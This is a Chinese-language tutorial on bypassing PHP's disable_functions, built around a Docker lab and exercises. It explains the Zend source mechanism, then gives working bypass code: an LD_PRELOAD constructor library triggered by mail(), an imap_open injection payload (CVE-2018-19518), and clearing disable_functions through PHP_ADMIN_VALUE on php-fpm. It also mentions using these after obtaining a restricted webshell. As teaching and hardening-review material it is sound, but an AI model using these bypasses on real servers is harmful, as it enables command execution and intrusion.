Disable Functions 绕过
========================================

本节导学
----------------------------------------
学完这一节，你能从源码层面说清 ``disable_functions`` 到底禁了什么，能用一个 webshell 判断目标禁了哪些函数，并能按剩余可用函数选出一条真正能执行命令的路径。
前置知识：``open_basedir`` 的检查位置见 ``language/php/basedir``；常见 PHP sink 见 ``language/php/sink``。
真实工作中这项技能用在两处：拿到受限 webshell 后要打通命令执行；加固评审时判断"只禁函数"是否足够。

原理
----------------------------------------
``disable_functions`` 不是"删掉函数"，而是"换掉函数的实现"。PHP 在启动阶段读配置，对每个被禁的函数名调用一次 ``zend_disable_function``，这个函数在内置函数表里找到对应条目，把处理器的指针改成一个固定报错的处理函数 ``display_disabled_function``。之后调用该函数时，参数检查照旧，实际执行什么都不做，只抛一条警告。

生活化的类比：这像把电话机上某个按键改接到一段录音上。按键还在，按下去有反应（一段"该功能已停用"的提示），但对面没人接。真正决定你能做什么的，是"还有哪些按键没被改线"，而不是这个键本身。

因果链压成一句：``disable_functions`` 是 ``PHP_INI_SYSTEM`` 级配置 → 只在进程启动时生效，运行时改不动 → 禁用只发生在 Zend 函数表这一层 → 任何"不经过这个函数表"的执行通道都还能用（子进程里调 libc、扩展里的 C 实现、FPM 传参改配置）。

源码上禁函数与禁类各有一个入口：
::

    ZEND_API int zend_disable_function(char *function_name, size_t function_name_length)
    {
        zend_internal_function *func;
        if ((func = zend_hash_str_find_ptr(CG(function_table), function_name, function_name_length))) {
            zend_free_internal_arg_info(func);
            func->fn_flags &= ~(ZEND_ACC_VARIADIC | ZEND_ACC_HAS_TYPE_HINTS | ZEND_ACC_HAS_RETURN_TYPE);
            func->num_args = 0;
            func->arg_info = NULL;
            func->handler = ZEND_FN(display_disabled_function);
            return SUCCESS;
        }
        return FAILURE;
    }

    ZEND_API int zend_disable_class(char *class_name, size_t class_name_length)
    {
        zend_class_entry *disabled_class;
        zend_string *key;

        key = zend_string_alloc(class_name_length, 0);
        zend_str_tolower_copy(ZSTR_VAL(key), class_name, class_name_length);
        disabled_class = zend_hash_find_ptr(CG(class_table), key);
        zend_string_release_ex(key, 0);
        if (!disabled_class) {
            return FAILURE;
        }
        INIT_CLASS_ENTRY_INIT_METHODS((*disabled_class), disabled_class_new);
        disabled_class->create_object = display_disabled_class;
        zend_hash_clean(&disabled_class->function_table);
        return SUCCESS;
    }

注意最后一行：禁类调用的是 ``zend_hash_clean``，把类的方法表整个清空。所以 ``disable_classes`` 比禁函数更彻底，禁掉的类连方法都不存在。

分类与判断
----------------------------------------
按绕过落点分三类，判据是"还能不能碰到没被换掉的 C 实现"。
- 换通道：用没被禁的同族函数，判据是"功能相似但名字不同"，如 ``pcntl_exec``、``proc_open``、``popen``、``mail``。
- 借扩展：借某个扩展内部的 C 代码去执行命令，判据是"该扩展已加载且其函数未禁"，典型是 ``imap_open``、``curl``。
- 借环境：在子进程或服务进程层面改配置，判据是"能控制环境变量或能连上 php-fpm"，典型是 ``LD_PRELOAD``、``PHP_ADMIN_VALUE``。

前置知识速查
----------------------------------------
- 配置级别：``disable_functions`` 与 ``disable_classes`` 都是 ``PHP_INI_SYSTEM``，``ini_set`` 一定失败。
- 报错文案：``system() has been disabled for security reasons``，括号里就是被禁的函数名。
- 读出清单：``ini_get('disable_functions')`` 返回配置里的原始字符串，比逐个试快。
- 常见顺序：``system``、``exec``、``shell_exec``、``passthru``、``popen``、``proc_open`` 通常一起禁，``putenv``、``mail``、``imap_open``、``pcntl_exec`` 常被漏掉。
- 版本影响：``imap_open`` 相关漏洞在 PHP 8 之前大量存在；``LD_PRELOAD`` 依赖 ``putenv`` 未被禁。

环境准备
----------------------------------------
- 复现环境：``docker run --rm -p PORT:80 -v SOURCE_DIR:/var/www/html php:7.4-apache``，在 php.ini 写 ``disable_functions=system,exec,shell_exec,passthru,popen,proc_open``。
- 编译与观察：``apt install -y gcc`` 用来编 ``LD_PRELOAD`` 的 ``.so``；``docker exec -it CONTAINER tail -f /var/log/apache2/error.log`` 看报错。
- 靶场：任意允许上传的练习环境，把本页的探测脚本传上去。

第一步：复现禁用并读出清单
----------------------------------------
::

    <?php
    system('id');
    echo "\n---\n";
    echo ini_get('disable_functions'), "\n";

应看到：先出现 ``system() has been disabled for security reasons`` 与空的输出，分隔线后打印出被禁函数清单。判读要点：警告里带函数名，说明禁用发生在调用层而不是语法层；清单里的字符串就是原始配置，可以直接拿来做排除法。

第二步：确认运行时改不动
----------------------------------------
::

    <?php
    var_dump(ini_set('disable_functions', ''));
    var_dump(ini_get('disable_functions'));

应看到：``bool(false)`` 与原清单不变。判读要点：这一条排除"用一马改配置再执行"的思路，接下来必须去别的层找通道。

第三步：用 LD_PRELOAD 在子进程里执行
----------------------------------------
原理是 ``mail()`` 会 fork 一个 sendmail 子进程，子进程继承环境变量，``LD_PRELOAD`` 指定的库会先于 libc 加载。
::

    // evil.c
    #define _GNU_SOURCE
    #include <stdlib.h>

    __attribute__((__constructor__)) void pwn(void) {
        unsetenv("LD_PRELOAD");
        system("CMD");   /* 换成真实命令，例如 id > /tmp/o.txt */
    }

    # 编译，注意目标架构要与容器一致
    gcc -shared -fPIC -o evil.so evil.c

    # 驱动脚本
    <?php
    putenv("LD_PRELOAD=/tmp/evil.so");
    mail("a@example.com", "s", "m", "");

应看到：``/tmp/o.txt`` 里出现命令输出。判读要点：条件三件套是 ``putenv`` 未禁、``mail`` 未禁、容器里有 sendmail 可执行文件；缺一个就换成 ``error_log()`` 或别的会 fork 的函数。

第四步：用 imap_open 借 C 层执行
----------------------------------------
``imap_open`` 把连接参数拼进 c-client 的命令行，历史版本里可以注入 shell 命令（CVE-2018-19518）。
::

    <?php
    $payload = "PAYLOAD";
    @imap_open("{localhost:143/imap}INBOX", "", "", 0, 1, array('DISABLE_AUTHENTICATOR' => $payload));

应看到：命令在目标上执行，输出需通过写文件或外带取回。判读要点：这条依赖 PHP 版本与 ``imap`` 扩展是否加载，先在本地同版本验证一次，别在目标上盲打。

第五步：从 FPM 侧整条解除
----------------------------------------
能连上 php-fpm 的 9000 端口时，最直接的办法是改这次请求的配置。
::

    # 构造含 PHP_VALUE / PHP_ADMIN_VALUE 的 fastcgi 请求
    # PHP_ADMIN_VALUE 里写：
    #   disable_functions =
    #   open_basedir =

    # 请求任意已存在的 php 文件后，验证
    curl -s "http://TARGET/info.php?c=id"

应看到：``ini_get('disable_functions')`` 变为空字符串，命令执行恢复正常。判读要点：``PHP_ADMIN_VALUE`` 优先级高于 php.ini，改的是单次请求，不落盘，最适合临时打通。

验证与判读
----------------------------------------
- 成功的硬证据是"命令输出落到响应或文件里"，仅看到函数不报错不算成功。
- 失败时先查三件事：目标是否真有这个函数、扩展是否加载、是否被 ``open_basedir`` 或 ``selinux`` 挡住了。
- ``mail()`` 返回 false 通常是 sendmail 不存在，换 ``error_log()`` 触发 fork。

常见坑
----------------------------------------
- 现象：``.so`` 传上去了但没反应。原因：容器是 alpine 用 musl，编译机是 glibc，架构或 libc 不匹配。
- 现象：``putenv`` 生效但 ``mail`` 报错。原因：``sendmail_path`` 指向不存在的文件，fork 都没发生。
- 现象：``ini_set`` 返回 true 但没变化。原因：返回值表示"写入被接受"，``PHP_INI_SYSTEM`` 项并不会真的改。
- 现象：``imap_open`` 直接 fatal。原因：扩展没加载，可用 ``extension_loaded('imap')`` 先判断。
- 现象：解禁后仍读不到文件。原因：那是 ``open_basedir`` 的问题，与函数禁用无关，见 ``language/php/basedir``。

练习
----------------------------------------
1. 写出一个脚本，逐个探测 30 个常见函数是否被禁，并以 JSON 输出结果
2. 在本地容器上复现 ``LD_PRELOAD`` 绕过，记录编译参数与依赖
3. 目标只禁了 ``system`` 与 ``exec``，用一条最短的路径拿到命令输出
4. 说明 ``disable_classes`` 与 ``disable_functions`` 在实现上的差别，说明为什么前者更彻底
5. 组合题：``disable_functions`` 与 ``open_basedir`` 同时开启、``putenv`` 也被禁，设计一条链

小结
----------------------------------------
原理：``disable_functions`` 在启动时把函数处理器换成报错 stub，属 ``PHP_INI_SYSTEM``，运行时不可改。
判据：``ini_get`` 拿清单，``extension_loaded`` 看扩展，剩下哪个通道就用哪个。
动作：先排除被禁项，再找同族函数、扩展 C 实现或进程层配置，用写文件作成功证据。

参考链接
----------------------------------------
- `PHP: disable_functions 配置说明 <https://www.php.net/manual/en/ini.core.php#ini.disable-functions>`_
- `PHP: 加载并运行扩展 <https://www.php.net/manual/en/ini.core.php#ini.disable-classes>`_
- `CVE-2018-19518 详情 <https://www.cvedetails.com/cve/cve-2018-19518>`_
- `Zend Engine 源码 <https://github.com/php/php-src/blob/master/Zend/zend_API.c>`_
